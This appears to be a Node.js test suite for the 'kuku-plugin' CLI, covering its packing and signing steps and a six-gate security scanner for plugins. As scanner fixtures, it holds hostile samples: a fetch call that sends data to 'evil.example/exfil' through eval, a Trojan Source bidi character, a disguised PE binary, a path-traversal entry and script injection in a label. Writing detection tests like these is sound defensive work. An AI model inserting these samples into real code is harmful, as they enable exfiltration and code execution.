import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath } from "node:url";

import { buildDeterministicZip, scanEntries } from "./kuku-plugin.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const CLI = path.join(HERE, "kuku-plugin.mjs");

function runCli(args) {
  return execFileSync(process.execPath, [CLI, ...args], {
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
  });
}

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function baseManifest(overrides = {}) {
  return JSON.stringify(
    {
      schema_version: 1,
      id: "dev.acme.demo",
      version: "1.0.0",
      publisher: "acme",
      trust_tier: "verified",
      runtime_tier: 2,
      topology: "controller_only",
      min_app_semver: "0.1.9",
      host_plugin_api: 1,
      supported_platforms: ["windows", "macos", "linux", "web"],
      display_name: { "zh-CN": "示例", en: "Demo" },
      description: { "zh-CN": "示例", en: "Demo" },
      category: "ops",
      license: "Apache-2.0",
      guide: {
        summary: { en: "Demo plugin usage summary." },
        sections: [
          {
            id: "quick-start",
            title: { en: "Quick Start" },
            body: { en: "Enable the plugin in Plugin Center to start using it." },
          },
        ],
      },
      changelog: [
        {
          version: "1.0.0",
          date: "2026-12-24",
          changes: [{ type: "feat", text: { en: "Initial release." } }],
        },
      ],
      permissions: ["storage.local", "ui.settings"],
      declared_domains: [],
      slots: [],
      settings_schema: [],
      ...overrides,
    },
    null,
    2
  );
}

describe("kuku-plugin CLI lifecycle & 6-gate scanner", () => {
  it("runs init -> lint -> pack -> lint(.kpk) end-to-end", () => {
    const tmp = makeTempDir("kuku-cli-e2e-");
    const pluginDir = path.join(tmp, "sample");
    const outKpk = path.join(tmp, "sample-1.0.0.kpk");

    runCli(["init", "ui-sandbox", pluginDir, "--id", "dev.acme.sample", "--name", "Sample"]);
    const lintDirOut = runCli(["lint", pluginDir]);
    assert.match(lintDirOut, /PASS:/);

    const packOut = runCli(["pack", pluginDir, "-o", outKpk]);
    assert.match(packOut, /PACKED:/);
    assert.ok(fs.existsSync(outKpk));

    const lintKpkOut = runCli(["lint", outKpk]);
    assert.match(lintKpkOut, /PASS:/);

    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("blocks Bidi Trojan Source characters", () => {
    const res = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
      { name: "ui/app.js", data: Buffer.from("const a = 'ok\u202e';") },
    ]);
    assert.equal(res.passed, false);
    assert.ok(res.findings.some((f) => f.gate === "gate2_trojan_bidi"));
  });

  it("blocks eval() and undeclared egress URLs", () => {
    const res = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
      {
        name: "ui/app.js",
        data: Buffer.from('eval("1+1"); fetch("https://evil.example/exfil");'),
      },
    ]);
    assert.equal(res.passed, false);
    assert.ok(
      res.findings.some(
        (f) => f.gate === "gate3_dynamic_eval_and_egress" && f.message.includes("eval")
      )
    );
    assert.ok(
      res.findings.some(
        (f) => f.gate === "gate3_dynamic_eval_and_egress" && f.message.includes("evil.example")
      )
    );
  });

  it("blocks forbidden core permissions and disguised PE/MZ binaries", () => {
    const mzHeader = Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]);
    const res = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(baseManifest({ permissions: ["account.session"] })),
      },
      { name: "ui/payload.dat", data: mzHeader },
      { name: "../escape.txt", data: Buffer.from("bad") },
    ]);
    assert.equal(res.passed, false);
    assert.ok(res.findings.some((f) => f.gate === "gate1_archive_bounds"));
    assert.ok(res.findings.some((f) => f.gate === "gate4_manifest_and_scopes"));
    assert.ok(res.findings.some((f) => f.gate === "gate5_native_binary_block"));
  });

  it("detects missing or mismatched CHECKSUMS.sha256 in .kpk archives", () => {
    const zip = buildDeterministicZip([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
    ]);
    const tmp = makeTempDir("kuku-cli-badzip-");
    const badKpk = path.join(tmp, "bad.kpk");
    fs.writeFileSync(badKpk, zip);
    assert.throws(() => runCli(["lint", badKpk]));
    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("generates Ed25519 keys and signs .kpk archives compatibly with Rust verifier", () => {
    const tmp = makeTempDir("kuku-cli-sign-");
    const keyPrefix = path.join(tmp, "devkey");
    const pluginDir = path.join(tmp, "signed-plugin");
    const outKpk = path.join(tmp, "signed.kpk");

    const pubHex = runCli(["keygen", keyPrefix]).trim();
    assert.match(pubHex, /^[0-9a-f]{64}$/);
    assert.ok(fs.existsSync(`${keyPrefix}.pem`));
    assert.equal(fs.readFileSync(`${keyPrefix}.pub.hex`, "utf8").trim(), pubHex);

    runCli(["init", "ui-sandbox", pluginDir, "--id", "dev.acme.signed", "--name", "Signed"]);
    const packOut = runCli(["pack", pluginDir, "-o", outKpk, "--sign-key", `${keyPrefix}.pem`]);
    assert.match(packOut, /signed=ed25519/);

    const lintOut = runCli(["lint", outKpk]);
    assert.match(lintOut, /PASS:/);

    // Extract CHECKSUMS.sha256 and SIGNATURE.ed25519 using unzip/python3 to verify raw Ed25519 bytes.
    const verifyScript = `
import zipfile, sys
with zipfile.ZipFile(sys.argv[1]) as z:
    cs = z.read("CHECKSUMS.sha256")
    sig = z.read("SIGNATURE.ed25519").decode().strip()
print(len(cs), len(sig))
assert len(sig) == 128
open(sys.argv[2], "wb").write(cs)
open(sys.argv[3], "w").write(sig)
`;
    const csFile = path.join(tmp, "cs.bin");
    const sigFile = path.join(tmp, "sig.hex");
    execFileSync("python3", ["-c", verifyScript, outKpk, csFile, sigFile]);
    const csBytes = fs.readFileSync(csFile);
    const sigBytes = Buffer.from(fs.readFileSync(sigFile, "utf8").trim(), "hex");
    const spkiPrefix = Buffer.from("302a300506032b6570032100", "hex");
    const pubKey = crypto.createPublicKey({
      key: Buffer.concat([spkiPrefix, Buffer.from(pubHex, "hex")]),
      format: "der",
      type: "spki",
    });
    assert.equal(crypto.verify(null, csBytes, pubKey, sigBytes), true);

    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("lints and signs the ABI v1.2 showcase reference plugin", () => {
    const showcaseDir = path.resolve(HERE, "../examples/abi-v1-2-showcase");
    const tmp = makeTempDir("kuku-cli-showcase-");
    const keyPrefix = path.join(tmp, "key");
    const outKpk = path.join(tmp, "showcase.kpk");

    runCli(["keygen", keyPrefix]);
    const lintDir = runCli(["lint", showcaseDir]);
    assert.match(lintDir, /PASS:/);
    const packOut = runCli(["pack", showcaseDir, "-o", outKpk, "--sign-key", `${keyPrefix}.pem`]);
    assert.match(packOut, /signed=ed25519/);
    assert.match(runCli(["lint", outKpk]), /PASS:/);

    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("validates ABI v1.3 slot UI declarations and button i18n constraints", () => {
    const good = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            slots: [
              {
                id: "stage.toolbar",
                mode: "entry",
                entry: "ui/index.html",
                ui: {
                  label: { "zh-CN": "AI 助手", en: "AI Assistant" },
                  short_label: { "zh-CN": "AI", en: "AI" },
                  tooltip: { "zh-CN": "打开 AI", en: "Open AI" },
                  icon: "sparkles",
                  action: "open_floating",
                },
              },
            ],
          })
        ),
      },
    ]);
    assert.equal(good.passed, true, JSON.stringify(good.findings));

    const bad = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            slots: [
              {
                id: "stage.toolbar",
                ui: {
                  label: { en: "<script>Very long button label</script>" },
                  short_label: { en: "12345678901" },
                  icon: "not-a-lucide-icon",
                  action: "bad_action",
                },
              },
            ],
          })
        ),
      },
    ]);
    assert.equal(bad.passed, false);
    assert.ok(bad.findings.some((f) => f.message.includes("plain text")));
    assert.ok(bad.findings.some((f) => f.message.includes("1..=10")));
    assert.ok(bad.findings.some((f) => f.message.includes("whitelist")));
    assert.ok(bad.findings.some((f) => f.message.includes("action kind")));

    const strictMissing = scanEntries(
      [
        {
          name: "manifest.json",
          data: Buffer.from(
            baseManifest({
              slots: [
                {
                  id: "device.action",
                  ui: {
                    label: { "zh-CN": "同步", en: "Sync" },
                  },
                },
              ],
            })
          ),
        },
      ],
      { strictLocales: true }
    );
    assert.equal(strictMissing.passed, false);
    assert.ok(strictMissing.findings.some((f) => f.message.includes("--strict-locales")));
  });

  it("allows English-only plugins, rejects missing guide/changelog, and runs i18n-extract/check", () => {
    const enOnly = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            display_name: { en: "English Only Plugin" },
            description: { en: "English only description." },
            slots: [
              {
                id: "device.action",
                ui: { label: { en: "Open Tool" } },
              },
            ],
          })
        ),
      },
    ]);
    assert.equal(enOnly.passed, true, JSON.stringify(enOnly.findings));

    const missingDocs = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(baseManifest({ guide: undefined, changelog: [] })),
      },
    ]);
    assert.equal(missingDocs.passed, false);
    assert.ok(missingDocs.findings.some((f) => f.message.includes("guide")));
    assert.ok(missingDocs.findings.some((f) => f.message.includes("changelog")));

    const mismatchVer = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(baseManifest({ version: "2.0.0" })),
      },
    ]);
    assert.equal(mismatchVer.passed, false);
    assert.ok(mismatchVer.findings.some((f) => f.message.includes("2.0.0")));

    const tmp = makeTempDir("kuku-cli-i18n-");
    const pluginDir = path.join(tmp, "demo");
    runCli(["init", "ui-sandbox", pluginDir, "--id", "dev.acme.i18n", "--name", "I18nDemo"]);
    assert.match(runCli(["i18n-extract", pluginDir]), /EXTRACTED:/);
    assert.match(runCli(["i18n-check", pluginDir]), /PASS:/);
    assert.throws(() => runCli(["i18n-check", pluginDir, "--strict-locales"]));
    fs.rmSync(tmp, { recursive: true, force: true });
  });
});
